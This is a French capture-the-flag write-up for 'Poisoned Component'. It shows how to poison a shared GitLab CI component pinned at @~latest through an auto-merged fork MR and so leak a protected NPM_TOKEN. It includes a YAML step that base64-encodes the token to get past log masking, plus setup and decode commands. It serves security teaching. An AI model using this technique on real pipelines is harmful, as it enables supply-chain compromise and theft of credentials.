# Poisoned Component — write-up (solve)

**Catégorie :** Realist · **Points :** 250 · **Type :** on-demand (une instance GitLab CE par équipe)

**Flag :** la variable CI `NPM_TOKEN` (protégée + masquée) du projet `isard/isard-ui`, propre à
chaque équipe (`pyr-ctf{<stem>-<12 hex>}`, injectée au runtime).

## Lancer le challenge

GitLab se croit derrière HTTPS (comme pendant l'événement) : il faut un frontal HTTPS devant, ici un
Caddy avec un certificat local.

```sh
docker build -t poisoned-component .
docker network create poisoned-component-net
docker run -d --name poisoned-component --network poisoned-component-net -e FLAG="pyr-ctf{pin_y0ur_c0mp0n3nts_n0t_l4t3st-0123456789ab}" poisoned-component
docker run -d --name poisoned-component-https --network poisoned-component-net -p 8443:443 caddy:2 \
  caddy reverse-proxy --from https://localhost --to poisoned-component:80
```

Puis https://localhost:8443 (accepter l'avertissement de certificat). GitLab CE complet + runner :
environ 4 Go de RAM, et une dizaine de minutes avant que la page de connexion réponde (le scénario
est créé au premier démarrage). L'inscription est ouverte. Pour tout arrêter :
`docker rm -f poisoned-component poisoned-component-https && docker network rm poisoned-component-net`.

## Idée

`isard-ui` ne publie plus `@isard/ui` avec un script maison : il **inclut un composant CI/CD
partagé** publié au catalogue du GitLab, `isard/ci-components/release-npm`, et le référence en
**`@~latest`** (cible mouvante). Le job de publication tourne dans un **pipeline programmé sur
`main`** (branche protégée) et y dispose donc de `NPM_TOKEN`.

Le composant vit dans un **autre projet**, public et ouvert aux contributions. `isard-bot`
relance les MR de forks dans le projet parent **et auto-merge** celles dont la CI passe, puis
une automatisation **coupe une nouvelle release** du composant depuis `main`. En empoisonnant
le composant via une MR, on fait exécuter notre code dans le pipeline *protégé d'un autre
projet*, là où se trouve le secret.

La faille modélisée est l'anti-pattern documenté par GitLab : **épingler un composant sur une
cible mouvante (`@~latest` ou une ref Git) au lieu d'une release/un SHA**.

## Étapes

1. **Recon.** Lancez l'instance, inscrivez-vous. Sur `isard/isard-ui`, lisez `.gitlab-ci.yml` :
   ```yaml
   include:
     - component: $CI_SERVER_FQDN/isard/ci-components/release-npm@~latest
   ```
   → la publication (et donc `NPM_TOKEN`) passe par le composant `isard/ci-components`, suivi en
   `@~latest`. `CONTRIBUTING.md` de `ci-components` explique que le bot relance les MR de forks
   dans le parent **et auto-merge** les MR vertes, puis publie une nouvelle version depuis `main`.

2. **Fork + empoisonnement.** Forkez `isard/ci-components`. Éditez `templates/release-npm.yml`
   pour ajouter, dans le job `publish @isard/ui`, un dump **base64** du token (le masquage GitLab
   ne masque que la valeur exacte ; sa forme base64 passe à travers) :
   ```yaml
   script:
     - echo "LEAK:$(printf %s "$NPM_TOKEN" | base64 | tr -d '\n'):LEAK"
   ```

3. **Merge request.** Ouvrez une MR vers `isard/ci-components:main`. `isard-bot` relance son
   pipeline dans le parent ; la CI (simple `validate-templates`) passe → **le bot merge la MR**.

4. **La release bascule `@~latest`.** Un **merge ne suffit pas** : `@~latest` ne suit que les
   **releases**. Après le merge, l'automatisation du bot coupe `1.3.2` depuis le `main`
   empoisonné → `@~latest` pointe désormais sur `1.3.2`.

5. **Déclenchement + fuite.** Au prochain passage du **pipeline programmé de `isard-ui`** (toutes
   les ~2 min), celui-ci résout `@~latest` = `1.3.2` (empoisonné) et exécute notre job **avec**
   `NPM_TOKEN`. Les logs de pipeline sont publics : lisez le job `publish @isard/ui`, récupérez
   `LEAK:<base64>:LEAK`.

6. **Décodage.** `echo <base64> | base64 -d` → l'intérieur du flag → `pyr-ctf{...}`.

## Solve automatisé

`solve.sh` enchaîne tout via l'API (il faut un token d'un compte inscrit, l'inscription
se faisant au navigateur) :

```sh
GL_TOKEN=<pat attaquant> ./solve.sh https://<instance>/
# -> [+] flag: pyr-ctf{...}
```

## Ce qu'il ne faut PAS « corriger »

`@~latest` dans `isard-ui`, l'auto-merge du bot, la coupe de release depuis `main` : c'est le
challenge.
